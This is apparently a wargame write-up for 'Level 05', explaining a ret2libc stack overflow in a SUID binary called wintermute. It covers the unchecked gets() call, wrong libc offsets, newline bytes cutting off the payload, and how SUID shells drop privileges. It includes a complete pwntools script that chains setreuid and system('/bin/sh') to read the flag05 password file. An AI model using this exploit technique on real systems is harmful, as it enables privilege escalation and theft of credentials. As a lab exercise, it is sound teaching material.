# Level 05

## Exploit explanation : ret2libc

This level is similar to Level 03. We have a SUID binary, `wintermute`, with a buffer overflow in the `run_query` function :

```c
static void run_query(void)
{
    char query[QUERY_SIZE]; // 96 bytes
    unsigned int h;

    printf("[WINTERMUTE] Query: ");
    fflush(stdout);

    gets(query); // <--- HERE, unlimited read

    // ...
}
```

The stack is not executable (`NX enabled`), so the same ret2libc principle applies. The interesting part of this level is the problems we encounter with the libc addresses, `gets()` and the SUID.

## Problems encountered

### Wrong libc addresses

At first, we used addresses from a different version of the libc. This resulted in a `SIGILL`, and GDB displayed `(bad)` instead of the expected instructions.

Even if the libc base address is the same as in Level 03, the offsets inside the library can be different between versions.

### Newline in the payload

The main problem of this level is that `gets()` stops reading as soon as it encounters a newline (`\n`, or `0x0a`).

One of the gadget addresses contained this byte in its little-endian representation. Although it was a valid address, `gets()` interpreted part of the binary input as the end of the line.

For example, consider this byte sequence :

```text
41 41 41 0a 42 42 42
         ^
         newline
```

Only the first three `A` characters are read into the buffer by `gets()`. The bytes after the newline remain in the input stream.

This explains why the input was truncated even though the generated data had the expected length.

### SUID and shell privileges

The binary belongs to `flag05`, but the shell initially reported the identity of `level05` instead.

The real UID and the effective UID are not necessarily the same when running a SUID binary. Some shells drop their effective privileges when these two values differ.

`setuid` and `setreuid` have different semantics : the former changes the user identity according to the process's privileges, while the latter allows the real and effective UIDs to be specified separately.

We also observed a `SIGSEGV`. This alone does not prove that the shell dropped its privileges or that a UID-changing call failed.


### Explaination of the exploit 

```Bash
import os
os.environ['TMPDIR'] = '/dev/shm'

from pwn import *

context.clear(arch='amd64', os='linux')
context.log_level = 'error'

POP_RDI      = 0x7ffff7d0f78b
POP_RSI_R15  = 0x7ffff7d0f789
RET          = 0x7ffff7c2882f
BINSH        = 0x7ffff7dcb42f
SYSTEM       = 0x7ffff7c58750
SETREUID     = 0x7ffff7d270d0
FLAG05_UID   = 1022

payload  = b'a' * 0x78
payload += p64(POP_RDI) + p64(FLAG05_UID)
payload += p64(POP_RSI_R15) + p64(FLAG05_UID) + p64(0)
payload += p64(SETREUID)
payload += p64(POP_RDI) + p64(BINSH)
payload += p64(RET)
payload += p64(SYSTEM)

io = process('/home/level05/wintermute')
io.send(payload + b'\n')
io.send(b'cat /home/flag05/.pass\n')
io.send(b'exit\n')

print(io.recvall(timeout=5).decode('latin-1', errors='replace'))

```

Like in Level 03, we use ret2libc because the stack is not executable. The offset between the buffer and the saved RIP is 120 bytes (0x78).

The main difference in this level is that one gadget address contains a 0x0a byte (\n). Since gets() stops reading at a newline, the input is truncated before being completely read. Gadgets with multiple pop instructions also consume additional values from the stack.

Another problem is the SUID behavior. setuid and setreuid behave differently for non-root processes, and /bin/sh can drop privileges when the real and effective UIDs differ.

We also need to respect the 16-byte stack alignment required by the x86-64 ABI to avoid crashes inside libc functions.

Finally, we use /dev/shm because our home directory is read-only, and process() instead of ssh() because we are already connected to the machine.